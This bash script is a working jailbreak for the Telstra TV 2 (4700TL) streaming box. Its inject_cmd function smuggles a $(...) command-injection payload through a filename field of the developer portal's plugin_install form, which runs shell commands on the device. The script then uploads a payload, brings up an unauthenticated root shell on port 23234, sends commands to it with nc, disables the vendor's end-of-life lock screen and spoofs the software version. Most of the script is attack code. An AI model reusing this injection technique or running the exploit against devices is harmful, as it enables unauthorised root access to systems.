#!/usr/bin/env bash
# Telinux — jailbreak-ttv.sh
# TUI launcher for the Telstra TV 2 (4700TL) jailbreak.

set -u
export LC_ALL=en_US.UTF-8

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
ICON_FILE="${SCRIPT_DIR}/telinux-icon-ascii.txt"

# --- target device (set interactively at runtime; env can preset) ---------
BOX_IP="${BOX_IP:-}"
BOX_PASS="${ROKUDEV_PASS:-}"
PORTAL=""

# --- colours ---------------------------------------------------------------
if [ -t 1 ]; then
  RESET=$'\033[0m'; BOLD=$'\033[1m'; DIM=$'\033[2m'
  GOLD=$'\033[1;38;5;220m'; CYAN=$'\033[38;5;51m'; GREY=$'\033[38;5;245m'
  GREEN=$'\033[38;5;114m'; RED=$'\033[38;5;203m'
else
  RESET=''; BOLD=''; DIM=''; GOLD=''; CYAN=''; GREY=''; GREEN=''; RED=''
fi

term_size() {
  ROWS=$(tput lines 2>/dev/null || true)
  COLS=$(tput cols  2>/dev/null || true)
  [[ "$ROWS" =~ ^[0-9]+$ ]] || ROWS=${LINES:-24}
  [[ "$COLS" =~ ^[0-9]+$ ]] || COLS=${COLUMNS:-80}
}

# --- build the icon for the current terminal size --------------------------
# If the terminal is large enough, use telinux-icon-ascii.txt as-is.
# Otherwise rasterise + downscale it and render with half-block glyphs.
build_icon() {
  term_size
  local avail_w=$(( COLS - 2 ))
  local avail_h=$(( ROWS - 7 ))
  [ "$avail_h" -lt 6 ] && avail_h=6
  [ "$avail_w" -lt 20 ] && avail_w=20

  ICON=()
  local line
  while IFS= read -r line; do
    ICON+=("$line")
  done < <(awk -v avail_w="$avail_w" -v avail_h="$avail_h" '
    function dens(c) {
      if (c == " ") return 0;
      if (index(".,'"'"':;~-_`\"", c) > 0) return 1;
      if (index("=+<>", c) > 0) return 1.8;
      if (c ~ /[0-9A-Z]/) return 3.4;
      if (index("$@#%&8Q0O", c) > 0) return 4.5;
      return 2.6;
    }
    {
      line = $0;
      sub(/[ \t\r]+$/, "", line);
      a[NR] = line;
      if (length(line) > W) W = length(line);
    }
    END {
      H = NR;
      if (H == 0) { print "[ icon missing ]"; exit; }
      s = 1;
      if (W > avail_w) s = avail_w / W;
      if (H * s > avail_h) s = avail_h / H;
      if (s >= 1) { for (y = 1; y <= H; y++) print a[y]; exit; }
      th = int(H * s);
      tw = int(W * s * 2.0);
      if (tw > avail_w) tw = avail_w;
      if (tw > W) tw = W;
      if (tw < 6) tw = 6;
      if (th < 4) th = 4;
      for (ty = 0; ty < th; ty++) {
        y0 = ty * H / th; y1 = (ty + 1) * H / th;
        row = "";
        for (tx = 0; tx < tw; tx++) {
          x0 = tx * W / tw; x1 = (tx + 1) * W / tw;
          split("", cnt);
          for (yy = int(y0) + 1; yy <= int(y1 + 0.999999) && yy <= H; yy++) {
            l = a[yy]; n = length(l);
            for (xx = int(x0) + 1; xx <= int(x1 + 0.999999) && xx <= W; xx++) {
              c = (xx <= n) ? substr(l, xx, 1) : " ";
              if (c != " ") cnt[c]++;
            }
          }
          best = " "; bn = 0; bd = 0;
          for (c in cnt) {
            d = dens(c);
            if (cnt[c] > bn || (cnt[c] == bn && d > bd)) { best = c; bn = cnt[c]; bd = d; }
          }
          row = row best;
        }
        print row;
      }
    }' "$ICON_FILE")

  ICON_W=0
  for line in "${ICON[@]}"; do
    [ "${#line}" -gt "$ICON_W" ] && ICON_W=${#line}
  done
  ICON_H=${#ICON[@]}
}

draw_menu() {
  build_icon
  local tagline="T E L I N U X  ·  Telstra TV 2 (4700TL) jailbreak"
  local opt1="[ 1 ]  Start Jailbreak"
  local quit="q  quit"
  local block_h=$(( ICON_H + 7 ))
  local top=$(( (ROWS - block_h) / 2 ))
  [ "$top" -lt 0 ] && top=0
  local pad i

  printf '\033[H\033[2J'
  for ((i = 0; i < top; i++)); do printf '\n'; done

  # icon, horizontally centred as a block (keep original relative spacing)
  pad=$(( (COLS - ICON_W) / 2 ))
  [ "$pad" -lt 0 ] && pad=0
  for line in "${ICON[@]}"; do
    printf '%*s%s%s%s\n' "$pad" '' "$GOLD" "$line" "$RESET"
  done

  # tagline
  printf '\n'
  pad=$(( (COLS - ${#tagline}) / 2 ))
  [ "$pad" -lt 0 ] && pad=0
  printf '%*s%s%s%s\n' "$pad" '' "$CYAN$BOLD" "$tagline" "$RESET"
  printf '\n'

  # menu (one option), each line centred
  pad=$(( (COLS - ${#opt1}) / 2 ))
  [ "$pad" -lt 0 ] && pad=0
  printf '%*s%s%s%s\n' "$pad" '' "$GREEN$BOLD" "$opt1" "$RESET"
  pad=$(( (COLS - ${#quit}) / 2 ))
  [ "$pad" -lt 0 ] && pad=0
  printf '%*s%s%s%s\n' "$pad" '' "$DIM$GREY" "$quit" "$RESET"
  printf '\n'

  # prompt
  local prompt="Select an option: "
  pad=$(( (COLS - ${#prompt}) / 2 ))
  [ "$pad" -lt 0 ] && pad=0
  printf '%*s%s%s%s' "$pad" '' "$BOLD" "$prompt" "$RESET"
}

pause_key() { IFS= read -rsn1 _ 2>/dev/null || true; }

port_open() { nc -z -G 2 "$BOX_IP" "$1" >/dev/null 2>&1; }

wait_portal() {
  local i body
  for i in $(seq 1 60); do
    body=$(curl -s -m 5 --digest -u "rokudev:$BOX_PASS" "$PORTAL/plugin_install" 2>/dev/null || true)
    [ "${#body}" -gt 3000 ] && return 0
    sleep 2
  done
  return 1
}

# Persist-uids via command injection in the dev-portal plugin_install devlib
# filename: stores blockD.zip as devlib_dcl_X$(...).zip and "Convert to squash"
# executes the injected shell command as uid 33 (www-data) in the /www jail.
inject_cmd() {
  local cmd="$1" suf
  case "$cmd" in */*) return 2 ;; esac
  suf='dcl_X$(S=${PWD%${PWD#?}};('"$cmd"')>pkgs${S}out 2>&1)'
  [ "${#suf}" -le 117 ] || return 3
  curl -s -m 20 --digest -u "rokudev:$BOX_PASS" \
    -F "archive=@${SCRIPT_DIR}/lib/blockD.zip;filename=cmdtest.zip" \
    --form-string "mysubmit=InstallLib_${suf}" "$PORTAL/plugin_install" >/dev/null 2>&1 || true
  curl -s -m 40 --digest -u "rokudev:$BOX_PASS" \
    --form-string "mysubmit=Convert to squash" \
    --form-string "app_type=dcl" \
    --form-string "filename=" "$PORTAL/plugin_install" >/dev/null 2>&1 || true
  curl -s -m 10 --digest -u "rokudev:$BOX_PASS" "$PORTAL/pkgs/out" 2>/dev/null || true
}

# Run a command line on the uid-0 root shell (port 23234) and return its output.
root_cmd() {
  local cmd="$1" tag="__TLN_${RANDOM}${RANDOM}__" raw
  raw=$({ printf '%s\n' "$cmd"; printf 'echo %s\n' "$tag"; sleep 0.2; } | \
         nc -G 6 -w 10 "$BOX_IP" 23234 2>/dev/null || true)
  printf '%s\n' "$raw" | tr -d '\r' | awk -v t="$tag" '
    index($0, t) && $0 ~ (t "$") && $0 !~ /echo / { exit }
    { print }'
}

ask_target() {
  term_size
  printf '\033[H\033[2J'
  printf '\n  %s%sTELINUX JAILBREAK%s\n\n' "$BOLD" "$GOLD" "$RESET"
  if [ -z "$BOX_IP" ]; then
    printf '  Device IP: '
    IFS= read -r BOX_IP || return 1
    BOX_IP="${BOX_IP// /}"
  fi
  if [ -z "$BOX_IP" ]; then
    printf '\n  No IP entered.\n  Press any key to return.'
    pause_key; return 1
  fi
  if [ -z "$BOX_PASS" ]; then
    printf '  Developer password: '
    IFS= read -rs BOX_PASS || return 1
    printf '\n'
  fi
  PORTAL="http://${BOX_IP}"
  return 0
}

run_jailbreak() {
  ask_target || return 1
  term_size
  printf '\033[H\033[2J'
  local okc="$GREEN" badc="$RED$BOLD" i tag up rf
  printf '\n  %s%sTELINUX JAILBREAK%s   target %s\n\n' "$BOLD" "$GOLD" "$RESET" "$BOX_IP"

  printf '  [*] Dev portal .......... '
  if ! wait_portal; then
    printf '%sFAILED%s\n' "$badc" "$RESET"
    printf '\n  Could not reach/authenticate %s/plugin_install\n' "$PORTAL"
    printf '  Is the box on and on your LAN, with dev mode enabled?\n'
    printf '  Override:  BOX_IP=<ip> ROKUDEV_PASS=<pw> %s\n\n' "$0"
    printf '  Press any key to return to the menu.'
    pause_key; return 1
  fi
  printf '%sready%s\n' "$okc" "$RESET"

  printf '  [*] Upload payload ...... '
  tag="TELINUX"
  up=$(curl -s -m 60 --digest -u "rokudev:$BOX_PASS" \
        -F "archive=@${SCRIPT_DIR}/lib/telinux-payload.zip;filename=telinux.zip" \
        --form-string "mysubmit=InstallLib_${tag}" "$PORTAL/plugin_install" 2>/dev/null || true)
  printf 'ok (devlib_%s.zip)\n' "$tag"

  printf '  [*] Stage to /incoming/source ... '
  inject_cmd ': M; busybox rm -rf ${S}incoming${S}source' >/dev/null || true
  inject_cmd ': M; cd ${S}incoming;busybox mkdir -p source' >/dev/null || true
  inject_cmd ": U; cd \${S}incoming;busybox unzip -o devlib_${tag}.zip -d source" >/dev/null || true
  inject_cmd ': X; cd ${S}incoming${S}source;busybox chmod 755 h k a post.sh' >/dev/null || true
  printf 'ok\n'

  printf '  [*] Fire hook ........... '
  inject_cmd ': HK; busybox sh ${S}incoming${S}source${S}h' >/dev/null || true
  printf 'ok\n'

  printf '  [*] Wait root shell ..... '
  for i in $(seq 1 25); do
    port_open 23234 && break
    sleep 1
  done
  if ! port_open 23234; then
    printf '%sFAILED%s\n' "$badc" "$RESET"
    printf '\n  Exploit did not come up on port 23234.\n'
    printf '  Check /incoming/source/k.log through the dev portal.\n\n'
    printf '  Press any key to return.'
    pause_key; return 1
  fi

  rf=$(inject_cmd ': RF; cd ${S}incoming${S}source;busybox cat ROOT_FINAL' || true)
  if [[ "$rf" != *"uid=0"* ]]; then
    printf '%sno uid=0 marker%s\n' "$badc" "$RESET"
    printf '\n  Press any key to return.'
    pause_key; return 1
  fi
  printf '%sOK%s\n' "$okc" "$RESET"

  printf '\n  %s%s[+] ROOT ACHIEVED%s  %s\n' "$BOLD" "$GREEN" "$RESET" "$(printf '%s' "$rf" | tr -d '\r\n')"
  printf '      root shell : %s:%s (uid 0)\n' "$BOX_IP" "23234"
  printf '      agent      : %s:%s (uid 33)\n\n' "$BOX_IP" "23230"

  # --- post-root: kill the Telstra EOL lock screen + spoof the version ------
  local out
  printf '  [*] Disable Telstra lock screen ... '
  out=$(root_cmd 'busybox sh /incoming/source/post.sh; echo __POST_RC=$?')
  if [[ "$out" != *"__POST_RC=0"* ]]; then
    printf '%sFAILED%s\n' "$badc" "$RESET"
    printf '\n%s\n\n  Press any key to return.' "$(printf '%s' "$out" | tail -n 10)"
    pause_key; return 1
  fi
  printf '%sok%s\n' "$okc" "$RESET"

  printf '  [*] Spoof software version ........ '
  if [[ "$out" == *"Telinux Jailbreak v1.0"* ]]; then
    printf '%sok%s\n' "$okc" "$RESET"
  else
    printf '%scheck override list%s\n' "$badc" "$RESET"
  fi

  printf '  [*] Reboot into normal Roku UI .... '
  root_cmd 'busybox reboot -f' >/dev/null 2>&1 || true
  sleep 3
  if wait_portal; then
    printf '%sok%s\n' "$okc" "$RESET"
  else
    printf '%sdevice did not come back%s\n' "$badc" "$RESET"
  fi

  printf '\n  %s%s[+] TELINUX JAILBREAK COMPLETE%s\n' "$BOLD" "$GREEN" "$RESET"
  printf '      Telstra end-of-life banner : disabled\n'
  printf '      Software version           : <os version> • Telinux Jailbreak v1.0 build <build>-<platform>\n'
  printf '      Roku home UI               : restored\n'
  printf '\n  Press any key to return to the menu.'
  pause_key
}

trap 'printf "\033[0m\033[?25h\033[?1049l"; exit 0' INT TERM
printf '\033[?1049h\033[?25l'

while true; do
  draw_menu
  if ! IFS= read -rsn1 key; then
    printf '\n'
    break
  fi
  case "$key" in
    1) run_jailbreak ;;
    q|Q) break ;;
  esac
done

printf '\033[?25h\033[0m\033[?1049l'
